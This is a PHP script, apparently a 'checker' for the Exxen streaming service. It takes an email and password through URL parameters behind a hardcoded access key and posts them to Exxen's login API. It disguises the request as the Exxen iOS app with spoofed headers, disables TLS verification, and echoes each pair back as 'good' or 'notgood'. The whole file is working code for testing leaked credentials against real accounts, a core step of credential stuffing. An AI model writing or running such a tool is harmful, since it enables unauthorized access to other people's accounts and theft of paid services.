<?php

$api_url = "https://api-crm.exxen.com/membership/login/email?key=90d806464edeaa965b75a40a5c090764";

$key = $_GET['key'] ?? '';
$email = $_GET['email'] ?? '';
$password = $_GET['password'] ?? '';

if ($key !== 'lagon') {
    die(json_encode(["error" => "Geçersiz key."]));
}

if (empty($email) || empty($password)) {
    die(json_encode(["error" => "Email ve şifre gerekli."]));
}

$ch = curl_init();

curl_setopt($ch, CURLOPT_URL, $api_url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_HTTPHEADER, [
    "Host: api-crm.exxen.com",
    "Origin: com.exxen.ios",
    "Content-Type: application/x-www-form-urlencoded; charset=utf-8",
    "Accept: */*",
    "User-Agent: Exxen/1.0.23 (com.exxen.ios; build:5; iOS 15.5.0) Alamofire/5.4.4",
    "Accept-Language: tr-TR;q=1.0",
    "Cache-Control: no-cache",
]);

$data = http_build_query([
    'Email' => $email,
    'Password' => $password,
    'RememberMe' => 'true',
]);

curl_setopt($ch, CURLOPT_POSTFIELDS, $data);

$response = curl_exec($ch);
$error = curl_error($ch);

curl_close($ch);

if ($error) {
    die(json_encode(["error" => "Bağlantı hatası: $error"]));
}

$response_data = json_decode($response, true);

if (isset($response_data['Success']) && $response_data['Success'] === true) {
    echo json_encode([
        "email" => $email,
        "password" => $password,
        "status" => "good"
    ]);
} else {
    echo json_encode([
        "email" => $email,
        "password" => $password,
        "status" => "notgood",
        "error" => $response_data['Message'] ?? 'Bilinmeyen hata'
    ]);
}

?>
